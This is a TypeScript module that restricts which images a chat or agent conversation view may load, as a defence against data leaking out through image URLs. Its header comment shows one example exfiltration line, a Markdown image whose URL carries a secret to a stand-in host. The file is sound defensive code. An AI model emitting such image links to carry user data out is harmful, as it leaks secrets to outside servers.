/**
 * Which images a conversation may load. Drawing an answer fetches every image URL in it, and a
 * URL can carry data out (`![](https://example.test/?q=<the secret>)`), from Markdown as much as
 * from raw `<img>`, `<picture>` or a `srcset`. So an image loads only from an origin the
 * embedding app names, or from a `data:` or `blob:` URL the app made for an attachment; any other
 * is never fetched, and is drawn as a link that names its host. There is no proxy.
 */

/** The origins images may load from, normalised (`https://assets.sprocket.test`). */
export interface ImagePolicy {
  readonly origins: ReadonlySet<string>;
}

/** No image loads from the network: the default. */
export const NO_IMAGES: ImagePolicy = { origins: new Set() };

/**
 * A policy for `origins`, each an `http(s)://host[:port]` (a path or a trailing slash is ignored).
 * Anything that is not an http or https URL is left out, so a typo allows nothing rather than
 * everything.
 */
export function makeImagePolicy(origins: readonly string[] = []): ImagePolicy {
  const allowed = new Set<string>();
  for (const origin of origins) {
    const url = webAddress(origin);
    if (url !== null) allowed.add(url.origin);
  }
  return { origins: allowed };
}

/** What an absolute web address starts with, written out: a scheme, then `//`. */
const ABSOLUTE_WEB_ADDRESS = /^https?:\/\//i;

/**
 * `value` as an absolute http or https address, or null. It must be written out in full
 * (`https://host/…`): parsed with no base, `https:/host/x` or `https:host/x` reads as that host,
 * while a page resolves it against its own address, so a check of the parsed origin would let
 * a request to the page's own origin through. A relative address would load from there too.
 */
export function webAddress(value: string): URL | null {
  const trimmed = value.trim();
  if (!ABSOLUTE_WEB_ADDRESS.test(trimmed)) return null;
  try {
    const url = new URL(trimmed);
    return url.protocol === 'http:' || url.protocol === 'https:' ? url : null;
  } catch {
    return null;
  }
}

/** Whether `src` may load: an absolute http or https URL on an allowed origin. */
export function imageSourceAllowed(policy: ImagePolicy, src: string): boolean {
  const url = webAddress(src);
  if (url === null) return false;
  // Credentials in the address would be sent to that origin; nobody writes an image that way.
  if (url.username !== '' || url.password !== '') return false;
  return policy.origins.has(url.origin);
}

/**
 * The image URLs of a `srcset`, read as HTML reads one: candidates separated by commas, each a
 * URL then optional descriptors, where a URL may itself hold commas and ends at whitespace.
 */
export function srcsetUrls(srcset: string): readonly string[] {
  const urls: string[] = [];
  let position = 0;
  const length = srcset.length;
  const isSpace = (character: string | undefined) =>
    character === ' ' ||
    character === '\t' ||
    character === '\n' ||
    character === '\f' ||
    character === '\r';
  while (position < length) {
    while (position < length && (isSpace(srcset[position]) || srcset[position] === ',')) {
      position += 1;
    }
    if (position >= length) break;
    const start = position;
    while (position < length && !isSpace(srcset[position])) position += 1;
    let url = srcset.slice(start, position);
    let endsCandidate = false;
    if (url.endsWith(',')) {
      url = url.replace(/,+$/, '');
      endsCandidate = true;
    }
    if (url !== '') urls.push(url);
    if (endsCandidate) continue;
    // Skip the descriptors, to the comma that ends the candidate (a parenthesis holds commas).
    let depth = 0;
    while (position < length) {
      const character = srcset[position];
      if (character === '(') depth += 1;
      else if (character === ')') depth = Math.max(0, depth - 1);
      else if (character === ',' && depth === 0) break;
      position += 1;
    }
  }
  return urls;
}

/** Whether every image of `srcset` may load (and it names at least one). */
export function srcsetAllowed(policy: ImagePolicy, srcset: string): boolean {
  const urls = srcsetUrls(srcset);
  return urls.length > 0 && urls.every((url) => imageSourceAllowed(policy, url));
}

/** The raster formats an attachment's preview may be drawn from. No SVG, no HTML. */
const ATTACHMENT_DATA_URL = /^data:image\/(?:png|jpeg|gif|webp|avif|bmp);base64,[a-z0-9+/=\s]*$/i;

/**
 * Whether `url`, which the app made for an attachment, may be drawn: a `blob:` URL (made by the
 * page itself, `URL.createObjectURL`) or a raster image as a `data:` URL. Neither reaches the
 * network. Markdown never gets this: an agent's `data:` image is refused like any other.
 */
export function attachmentPreviewAllowed(url: string): boolean {
  return url.startsWith('blob:') || ATTACHMENT_DATA_URL.test(url);
}

/** The host a refused image names, or null when its address is not a web address. */
export function imageHost(src: string): string | null {
  return webAddress(src)?.host ?? null;
}
